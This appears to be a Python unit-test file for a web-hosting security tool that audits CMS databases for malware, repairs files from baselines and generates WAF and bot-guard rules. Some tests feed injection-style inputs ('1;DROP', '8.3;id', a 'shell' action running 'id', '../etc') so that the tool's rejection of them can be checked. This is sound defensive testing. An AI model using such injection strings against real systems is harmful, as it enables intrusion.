            elif args[-4:] == ['db', 'tables', '--scope=blog', '--format=list']:
                output, rc = b'wp_posts\nwp_postmeta\nwp_options\n', 0
            elif 'query' in args:
                output = candidate.encode() if b'FROM `wp_posts`' in kwargs['input'] else b''
                # The fake database never sees data from wp-config; it only receives fixed SELECT statements.
                self.assertIn(b'SELECT ', kwargs['input'])
                self.assertIn(b'LIMIT 101', kwargs['input'])
                self.assertNotIn(b'UPDATE ', kwargs['input'])
                rc = 1 if fail_query else 0
            else:
                self.fail('Unexpected WP-CLI invocation: %r' % args)
            kwargs['stdout'].write(output)
            return type('Result', (), {'returncode': rc})()

        with mock.patch.object(m.h, 'binary', return_value=str(path)), \
                mock.patch.object(m.subprocess, 'run', side_effect=fake_run):
            result = m.wordpress_database_audit('example.com')
        self.assertGreaterEqual(len(calls), 3)
        return result

    def test_wordpress_database_audit_reports_only_safe_identifiers_read_only(self):
        result = self.fake_wp_db_cli('42\tpost_content\tobfuscated-execution\n')
        self.assertEqual(result['status'], 'candidates')  # Optional comment tables are absent.
        self.assertEqual(result['findings'], [{'table': 'posts', 'row_id': '42',
                                                'column': 'post_content', 'rule': 'obfuscated-execution'}])
        self.assertNotIn('payload', json.dumps(result))
        self.assertTrue(any(item['type'] == 'cms_database_indicators' for item in m.h.incident_list()))

    def test_wordpress_database_audit_rejects_non_numeric_database_identifiers(self):
        result = self.fake_wp_db_cli('1;DROP\tpost_content\tobfuscated-execution\n')
        self.assertEqual(result['status'], 'partial')
        self.assertEqual(result['findings'], [])

    def test_wordpress_database_audit_marks_database_query_failure_partial(self):
        result = self.fake_wp_db_cli(candidate='', fail_query=True)
        self.assertEqual(result['status'], 'partial')
        self.assertEqual(result['findings'], [])

    def fake_wp_database_stream(self, dump=b'CREATE TABLE wp_posts (id INT);', clam_hit=False, export_rc=0):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        temporary = tempfile.TemporaryDirectory(prefix='guardian-wp-db-clam-test-', dir='/var/lib')
        self.addCleanup(temporary.cleanup)
        folder = pathlib.Path(temporary.name)
        os.chmod(folder, 0o755)
        wp = folder / 'wp'
        wp.write_text('#!/bin/sh\ncase " $* " in *" db export - "*) ;; *) exit 41;; esac\n'
                      '[ "$(id -u)" = "65534" ] || exit 42\n'
                      'printf %s ' + shlex.quote(dump.decode('ascii')) + '\nexit ' + str(export_rc) + '\n')
        os.chmod(wp, 0o755)
        clam = folder / 'clamscan'
        clam.write_text('#!/bin/sh\n[ "$(id -u)" = "65534" ] || exit 42\n'
                        'payload=$(cat)\n' +
                        ('case "$payload" in *MALWARE*) printf "stdin: Test.Database.Malware FOUND\\n"; exit 1;; esac\n'
                         if clam_hit else '') + 'exit 0\n')
        os.chmod(clam, 0o755)

        def which(paths):
            return str(wp if paths == m.WP_CLI_PATHS else clam)

        with mock.patch.object(m.h, 'binary', side_effect=which):
            return m.wordpress_database_clamav_audit('example.com')

    def test_wordpress_database_clamav_stream_clean_export_without_dump_file(self):
        payload = b'CREATE TABLE wp_posts (id INT);'
        result = self.fake_wp_database_stream(payload)
        self.assertEqual(result['status'], 'no_signatures')
        self.assertEqual(result['bytes_scanned'], len(payload))
        self.assertEqual(result['findings'], [])
        self.assertNotIn('CREATE TABLE', json.dumps(result))

    def test_wordpress_database_clamav_stream_reports_signature_only(self):
        result = self.fake_wp_database_stream(b'INJECTED_MALWARE_ROW', clam_hit=True)
        self.assertEqual(result['status'], 'found')
        self.assertEqual(result['findings'], [{'signature': 'Test.Database.Malware',
                                               'rule': 'clamav-database-signature'}])
        self.assertNotIn('INJECTED', json.dumps(result))
        self.assertTrue(any(item['type'] == 'cms_database_indicators' for item in m.h.incident_list()))

    def test_wordpress_database_clamav_stream_limit_is_partial_not_clean(self):
        with mock.patch.object(m, 'WP_DB_SIGNATURE_MAX_BYTES', 4):
            result = self.fake_wp_database_stream(b'larger-than-limit')
        self.assertEqual(result['status'], 'partial')
        self.assertTrue(result['truncated'])
        self.assertLessEqual(result['bytes_scanned'], 4)

    def test_wordpress_database_clamav_export_failure_is_not_clean(self):
        result = self.fake_wp_database_stream(b'', export_rc=5)
        self.assertEqual(result['status'], 'partial')
        self.assertIn('Datenbankexport', result['error'])

    def test_joomla_database_config_reads_only_static_literal_properties(self):
        config = self.write_site(
            'configuration.php',
            b'<?php class JConfig { public $dbtype = "mysqli"; public $host = "127.0.0.1"; '
            b'public $user = "joomla_user"; public $password = "p\\"ass"; '
            b'public $db = "joomla_db"; public $dbprefix = "jml_"; }')
        parsed = m.static_joomla_database_config(config, self.web)
        self.assertEqual(parsed['host'], '127.0.0.1')
        self.assertEqual(parsed['user'], 'joomla_user')
        self.assertEqual(parsed['password'], 'p"ass')
        self.assertEqual(parsed['db'], 'joomla_db')
        self.assertEqual(parsed['prefix'], 'jml_')

    def test_joomla_database_config_rejects_dynamic_credentials(self):
        config = self.write_site(
            'configuration.php',
            b'<?php class JConfig { public $host = "localhost"; public $user = "u"; '
            b'// public $password = "stale-commented-value";\n'
            b'public $password = getenv("DB_PASSWORD"); public $db = "joomla_db"; }')
        with self.assertRaisesRegex(ValueError, 'statische Literale'):
            m.static_joomla_database_config(config, self.web)

    def test_magento_database_config_parses_literal_return_array_without_execution(self):
        config = self.write_site(
            'app/etc/env.php',
            b"<?php return ['db' => ['table_prefix' => 'mg_', 'connection' => ['default' => "
            b"['host' => 'localhost', 'dbname' => 'shop', 'username' => 'shop_user', "
            b"'password' => 'secret', 'port' => 3307]]]];")
        parsed = m.magento_database_config(config, self.web)
        self.assertEqual(parsed, {'host': 'localhost', 'user': 'shop_user', 'password': 'secret',
                                  'db': 'shop', 'prefix': 'mg_', 'port': 3307})

    def test_magento_database_config_rejects_php_expressions(self):
        config = self.write_site(
            'app/etc/env.php',
            b"<?php return ['db' => ['connection' => ['default' => "
            b"['host' => 'localhost', 'dbname' => 'shop', 'username' => 'u', "
            b"'password' => getenv('DB_PASSWORD')]]]];")
        with self.assertRaisesRegex(ValueError, 'Dynamischer PHP-Konfigurationswert'):
            m.magento_database_config(config, self.web)

    def test_joomla_clamav_export_uses_private_option_file_and_stream(self):
        self.write_site(
            'configuration.php',
            b'<?php class JConfig { public $dbtype = "mysqli"; public $host = "localhost"; '
            b'public $user = "joomla_user"; public $password = "test-secret"; '
            b'public $db = "joomla_db"; }')
        temporary = tempfile.TemporaryDirectory(prefix='guardian-cms-db-test-', dir='/var/lib')
        self.addCleanup(temporary.cleanup)
        folder = pathlib.Path(temporary.name)
        os.chmod(folder, 0o755)
        dump = folder / 'mysqldump'
        observed = folder / 'observed-option-path'
        observed.touch()
        os.chmod(observed, 0o666)
        dump.write_text(
            '#!/bin/sh\n'
            '[ "$(id -u)" = "65534" ] || exit 42\n'
            'case "$1" in --defaults-extra-file=*) option=$(echo "$1" | cut -d= -f2-);; *) exit 43;; esac\n'
            'printf %s "$option" > ' + shlex.quote(str(observed)) + '\n'
            '[ "$(stat -c %a "$option")" = "600" ] || exit 44\n'
            'grep -Fq test-secret "$option" || exit 45\n'
            'case " $* " in *test-secret*) exit 46;; esac\n'
            'printf "CREATE TABLE jml_content (id INT);"\n')
        os.chmod(dump, 0o755)
        clam = folder / 'clamscan'
        clam.write_text('#!/bin/sh\n[ "$(id -u)" = "65534" ] || exit 42\ncat >/dev/null\nexit 0\n')
        os.chmod(clam, 0o755)

        def which(paths):
            if paths == ('/usr/bin/mysqldump', '/usr/bin/mariadb-dump', '/bin/mysqldump'):
                return str(dump)
            if paths == m.h.CLAM_PATHS:
                return str(clam)
            return None

        with mock.patch.object(m.h, 'binary', side_effect=which):
            result = m.cms_database_clamav_audit('example.com', 'joomla')
        self.assertEqual(result['cms'], 'joomla')
        self.assertEqual(result['status'], 'no_signatures')
        self.assertNotIn('test-secret', json.dumps(result))
        self.assertTrue(observed.exists())
        self.assertFalse(pathlib.Path(observed.read_text()).exists())

    def test_repair_preserves_original_and_rollback_refuses_user_changes(self):
        self.write_site('index.php', b'GOOD')
        os.chmod(self.web / 'index.php', 0o600)
        self.clean_report()
        m.baseline('example.com', True)
        baseline_id = m.config()['baselines']['example.com']['id']
        report = self.malware_report()
        m.repair_one(report['id'], 0)
        self.assertEqual((self.web / 'index.php').read_bytes(), b'GOOD')
        self.assertEqual((self.web / 'index.php').stat().st_mode & 0o777, 0o600)
        finding = m.h.load_job(report['id'])['findings'][0]
        self.assertEqual(finding['baseline'], baseline_id)
        self.assertEqual(finding['repaired_sha256'], m.digest(b'GOOD'))
        self.assertEqual((m.h.ROOT / 'quarantine' / finding['quarantine_id']).read_bytes(), b'BAD')
        self.write_site('index.php', b'USER_UPDATE')
        with self.assertRaises(ValueError):
            m.repair_rollback(report['id'], 0)
        self.assertEqual((self.web / 'index.php').read_bytes(), b'USER_UPDATE')
        self.write_site('index.php', b'GOOD')
        m.repair_rollback(report['id'], 0)
        self.assertEqual((self.web / 'index.php').read_bytes(), b'BAD')
        self.assertEqual((m.h.ROOT / 'quarantine' / finding['quarantine_id']).read_bytes(), b'GOOD')

    def test_modified_finding_is_never_replaced(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        m.baseline('example.com', True)
        report = self.malware_report()
        self.write_site('index.php', b'USER_UPDATE')
        with self.assertRaises(ValueError):
            m.repair_one(report['id'], 0)
        self.assertEqual((self.web / 'index.php').read_bytes(), b'USER_UPDATE')

    def test_baseline_tampering_and_unknown_files_are_rejected(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        m.baseline('example.com', True)
        item = m.config()['baselines']['example.com']
        blob = m.root() / 'baselines' / item['id'] / m.digest(b'GOOD')
        blob.write_bytes(b'TAMPERED')
        report = self.malware_report()
        with self.assertRaises(ValueError):
            m.repair_one(report['id'], 0)
        self.assertEqual((self.web / 'index.php').read_bytes(), b'BAD')

    def test_autorepair_off_by_default_and_enabled_only_for_selected_baseline(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        m.baseline('example.com', True)
        report = self.malware_report()
        m.auto_repair(report['id'])
        self.assertEqual((self.web / 'index.php').read_bytes(), b'BAD')
        m.repair_set('example.com', 'on')
        m.auto_repair(report['id'])
        self.assertEqual((self.web / 'index.php').read_bytes(), b'GOOD')

    def test_reputation_consent_private_ips_schema_and_cache(self):
        for ip in ('127.0.0.1', '10.0.0.1', '::1', 'invalid'):
            with self.assertRaises(ValueError):
                m.reputation(ip)
        with self.assertRaises(ValueError):
            m.reputation('8.8.8.8')
        m.cloud_save({'abuseipdb_key': 'a' * 80, 'consent': True})
        with mock.patch.object(m, 'api_json', return_value={'data': {'ipAddress': '8.8.8.8',
                               'abuseConfidenceScore': 42, 'totalReports': 3}}) as fetch:
            self.assertEqual(m.reputation('8.8.8.8')['score'], 42)
            self.assertEqual(m.reputation('8.8.8.8')['score'], 42)
            fetch.assert_called_once()
        with mock.patch.object(m, 'api_json', return_value={'data': {'ipAddress': '1.1.1.2', 'abuseConfidenceScore': 5}}):
            with self.assertRaises(ValueError):
                m.reputation('1.1.1.1')

    def test_ignore_hash_is_domain_scoped_visible_and_reversible(self):
        sha = m.digest(b'known false positive')
        report = self.malware_report(b'known false positive')
        m.ignore_hash_set('example.com', sha, 'add')
        self.assertEqual(m.config()['ignore_hashes']['example.com'], [sha])
        finding = {'path': 'cache.php', 'state': 'found', 'fingerprint': {'sha256': sha}}
        self.assertEqual(m.h.annotate_ignored_findings('example.com', [finding]), 1)
        self.assertTrue(finding['ignored'])
        other = {'fingerprint': {'sha256': sha}}
        self.assertEqual(m.h.annotate_ignored_findings('other.example', [other]), 0)
        self.assertFalse(other['ignored'])
        self.assertIn(sha, m.public_status()['ignore_hashes']['example.com'])
        with self.assertRaises(ValueError):
            m.ignore_hash_set('example.com', 'invalid', 'add')
        with self.assertRaises(ValueError):
            m.repair_one(report['id'], 0)
        m.ignore_hash_set('example.com', sha, 'remove')
        restored = {'fingerprint': {'sha256': sha}}
        self.assertEqual(m.h.annotate_ignored_findings('example.com', [restored]), 0)
        self.assertFalse(restored['ignored'])

    def test_global_ignore_hash_applies_to_all_domains_but_keeps_finding_visible(self):
        sha = m.digest(b'global known false positive')
        report = self.malware_report(b'global known false positive')
        m.global_ignore_hash_set(sha, 'add')
        finding = {'path': 'cache.php', 'state': 'found', 'fingerprint': {'sha256': sha}}
        self.assertEqual(m.h.annotate_ignored_findings('other.example', [finding]), 1)
        self.assertTrue(finding['ignored'])
        self.assertEqual(finding['ignore_scope'], 'global')
        self.assertIn(sha, m.public_status()['global_ignore_hashes'])
        with self.assertRaisesRegex(ValueError, 'Ignore-Liste'):
            m.repair_one(report['id'], 0)
        with self.assertRaisesRegex(ValueError, 'globaler Ignore-List-Eintrag'):
            m.global_ignore_hash_set('invalid', 'add')
        m.global_ignore_hash_set(sha, 'remove')
        restored = {'fingerprint': {'sha256': sha}}
        self.assertEqual(m.h.annotate_ignored_findings('other.example', [restored]), 0)
        self.assertFalse(restored['ignored'])
    def test_status_never_contains_provider_secrets(self):
        m.cloud_save({'abuseipdb_key': 'ABUSE_SECRET_12345', 'turnstile_sitekey': 'SITE_KEY_12345',
                      'turnstile_secret': 'TURNSTILE_SECRET_12345', 'consent': True})
        with mock.patch.object(m, 'PHP_BASE', self.base / 'missing'):
            output = json.dumps(m.public_status())
        for key in ('ABUSE_SECRET_12345', 'TURNSTILE_SECRET_12345'):
            self.assertNotIn(key, output)
        self.assertEqual(os.stat(m.root() / 'config.json').st_mode & 0o777, 0o600)

    def test_bot_install_preserves_ini_and_refuses_external_prepend(self):
        self.write_site('.user.ini', b'memory_limit=128M\n')
        m.cloud_save({'turnstile_sitekey': 'SITE_KEY_12345', 'turnstile_secret': 'TURNSTILE_SECRET_12345', 'consent': True})
        with mock.patch.object(m, 'run', return_value='OK'):
            m.bots_set('example.com', 'on', 'wordpress')
            data = (self.web / '.user.ini').read_bytes()
            self.assertIn(b'auto_prepend_file', data)
            self.assertIn(b'memory_limit=128M', data)
            self.assertEqual(m.config()['bots']['example.com']['profile'], 'wordpress')
            with self.assertRaises(ValueError):
                m.cloud_save({'clear': True, 'consent': False})
            m.bots_set('example.com', 'off')
        self.assertEqual((self.web / '.user.ini').read_bytes(), b'memory_limit=128M\n')
        guard = pathlib.Path(m.config()['bots']['example.com']['guard']).read_text()
        self.assertNotIn('TURNSTILE_SECRET_12345', guard)
        self.assertIn('Guardian disabled', guard)
        self.write_site('.user.ini', b'auto_prepend_file=/external.php\n')
        with self.assertRaises(ValueError):
            m.bots_set('example.com', 'on', 'wordpress')

    def test_bot_profile_accepts_only_fixed_profiles(self):
        for profile in ('/wp-login.php', '.*', 'legacy', None):
            with self.subTest(profile=profile), self.assertRaisesRegex(ValueError, '(?i)profil'):
                m.bots_set('example.com', 'on', profile)

    def test_bot_disable_refuses_changed_ini(self):
        m.cloud_save({'turnstile_sitekey': 'SITE_KEY_12345', 'turnstile_secret': 'TURNSTILE_SECRET_12345', 'consent': True})
        with mock.patch.object(m, 'run', return_value='OK'):
            m.bots_set('example.com', 'on', 'joomla')
        self.write_site('.user.ini', b'USER CONFIG')
        with self.assertRaises(ValueError):
            m.bots_set('example.com', 'off')
        self.assertEqual((self.web / '.user.ini').read_bytes(), b'USER CONFIG')

    def test_waf_rules_fixed_ids_limits_and_modes(self):
        rules = m.waf_rules('example.com', 'enforce', 120)
        self.assertIn('deny,status:429', rules)
        self.assertIn('initcol:ip=%{REMOTE_ADDR}', rules)
        self.assertEqual(rules.count('expirevar:'), 1)
        self.assertNotIn('deny', m.waf_rules('example.com', 'detect', 120))
        self.assertEqual(m.waf_rules('example.com', 'off', 120), '')
        for domain, mode, limit in [('../etc', 'detect', 120), ('example.com', 'root', 120), ('example.com', 'detect', 0)]:
            with self.assertRaises(ValueError):
                m.waf_rules(domain, mode, limit)

    def test_waf_path_scope_rules(self):
        only = m.waf_rules('example.com', 'enforce', 120, 'only', '/wp-login.php\n/api/')
        self.assertIn('SecRule REQUEST_URI "@rx ^(?:/wp-login[.]php(?:[/?#]|$)|/api/)"', only)
        self.assertIn('id:9974104', only)
        self.assertIn('SecRule TX:guardian_in_scope "@eq 1"', only)
        self.assertEqual(only.count('SecRule TX:guardian_in_scope "@eq 1"'), 2)
        except_rules = m.waf_rules('example.com', 'detect', 120, 'except', '/xmlrpc.php')
        self.assertIn('SecRule REQUEST_URI "!@rx ^(?:/xmlrpc[.]php(?:[/?#]|$))"', except_rules)
        self.assertIn('id:9974100', except_rules)
        all_rules = m.waf_rules('example.com', 'detect', 120, 'all', '/ignored')
        self.assertNotIn('REQUEST_URI', all_rules)
        self.assertEqual(m.waf_paths('/a.php, /b/\n/a.php'), ['/a.php', '/b/'])
        for bad in ['../x', '/a b', 'relative', '/a?x=1']:
            with self.assertRaises(ValueError):
                m.waf_rules('example.com', 'detect', 120, 'only', bad)
        with self.assertRaises(ValueError):
            m.waf_rules('example.com', 'detect', 120, 'only', '')
        with self.assertRaises(ValueError):
            m.waf_rules('example.com', 'detect', 120, 'bogus', '/x')

    def test_php_backup_and_rollback_check_current_hash(self):
        php = self.base / 'php/8.3'
        (php / 'etc').mkdir(parents=True)
        ini = php / 'etc/php.ini'
        ini.write_bytes(b'old config')
        with mock.patch.object(m, 'handler', return_value=php), mock.patch.object(m, 'reload_handler') as reload:
            backup = m.php_backup('8.3')
            ini.write_bytes(b'new config')
            with self.assertRaises(ValueError):
                m.php_restore('8.3', backup['id'], '0' * 64)
            m.php_restore('8.3', backup['id'], m.digest(b'new config'))
            self.assertEqual(ini.read_bytes(), b'old config')
            reload.assert_called_once_with('8.3')

    def test_runtime_failed_reload_restores_original_config(self):
        php = self.base / 'php/8.3'
        (php / 'etc').mkdir(parents=True)
        ini = php / 'etc/php.ini'
        original = (m.BEGIN + 'extension=snuffleupagus.so\n' + m.END).encode()
        ini.write_bytes(original)
        with mock.patch.object(m, 'handler', return_value=php), \
             mock.patch.object(m, 'reload_handler', side_effect=[ValueError('failed'), None]):
            with self.assertRaises(ValueError):
                m.runtime_set('8.3', 'off', m.digest(original))
        self.assertEqual(ini.read_bytes(), original)

    def test_unknown_action_and_shell_injection_rejected(self):
        with self.assertRaises(ValueError):
            m.dispatch({'action': 'shell', 'command': 'id'})
        with self.assertRaises(ValueError):
            m.handler('8.3;id')
        with self.assertRaises(ValueError):
            m.repair_rollback('a' * 32, -1)

    def test_diagnostics_contains_checks_not_keys(self):
        with mock.patch.object(m, 'run', return_value='TEST'), \
             mock.patch.object(m.h, 'fail2ban_status', return_value={}), \
             mock.patch.object(m.h, 'waf_status', return_value={'available': False}), \
             mock.patch.object(m.h, 'monitor_status', return_value=[]):
            result = m.diagnostics('example.com')
        self.assertEqual(len(result['checks']), 6)
        self.assertTrue(all(check['ok'] for check in result['checks']))


if __name__ == '__main__':
    unittest.main()
